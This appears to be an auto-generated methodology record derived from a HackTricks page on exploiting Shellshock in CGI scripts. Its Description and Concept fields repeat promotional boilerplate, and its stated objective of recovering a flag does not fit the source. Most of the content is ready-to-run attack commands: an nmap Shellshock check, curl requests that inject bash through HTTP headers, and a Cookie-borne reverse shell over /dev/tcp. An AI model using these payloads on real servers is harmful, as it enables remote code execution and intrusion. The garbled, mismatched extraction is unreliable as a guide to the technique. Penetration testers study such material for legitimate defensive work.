# Information

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E46A20C1C13AFEA2`
> Repository: shishirsub10/hacktricks
> Original path: network-services-pentesting/pentesting-web/cgi.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/network-services-pentesting/pentesting-web/cgi.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your company advertised in HackTricks or download HackTricks in PDF Check the SUBSCRIPTION PLANS! Get the official PEASS & HackTricks swag Discover The PEASS Family, our collection of exclusive NFTs Join the 💬 Discord group or the telegram group or follow us on Twitter 🐦 @carlospolopm. Share your hacking tricks by submitting PRs to the HackTricks and HackTricks Cloud github repos.

## Concept

Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your company advertised in HackTricks or download HackTricks in PDF Check the SUBSCRIPTION PLANS! Get the official PEASS & HackTricks swag Discover The PEASS Family, our collection of exclusive NFTs Join the 💬 Discord group or the telegram group or follow us on Twitter 🐦 @carlospolopm. Share your hacking tricks by submitting PRs to the HackTricks and HackTricks Cloud github repos.

## Objective

Reproduce the documented solution for Information and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Test
- Curl \(reflected, blind and out-of-band\)
- Curl \(reflected, blind and out-of-band\)** (command 2)

## Tools

nmap, nikto, curl, netcat, python, file, tcpdump

## Phases

### analysis: **Test**

Most tests are based in echo something and expect that that string is returned in the web response. If you think a page may be vulnerable, search for all the cgi pages and test them. Nmap

```bash
nmap {target_ip} -p 80 --script=http-shellshock --script-args uri=/cgi-bin/admin.cgi
```

**Expected:** returned in the web response.

### analysis: **Curl \(reflected, blind and out-of-band\)**

Shellsocker

```bash
# Reflected
curl -H 'User-Agent: () { :; }; echo "VULNERABLE TO SHELLSHOCK"' http://{target_ip}/cgi-bin/admin.cgi 2>/dev/null| grep 'VULNERABLE'
# Blind with sleep (you could also make a ping or web request to yourself and monitor that oth tcpdump)
curl -H 'User-Agent: () { :; }; /bin/bash -c "sleep 5"' http://{target_ip}/cgi-bin/admin.cgi
# Out-Of-Band Use Cookie as alternative to User-Agent
curl -H 'Cookie: () { :;}; /bin/bash -i >& /dev/tcp/{target_ip}/4242 0>&1' http://{target_ip}/cgi-bin/user.sh
```

### analysis: **Curl \(reflected, blind and out-of-band\)** (command 2)

Shellsocker

```bash
python shellshocker.py http://{target_ip}/cgi-bin/admin.cgi
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `network-services-pentesting/pentesting-web/cgi.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/network-services-pentesting/pentesting-web/cgi.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
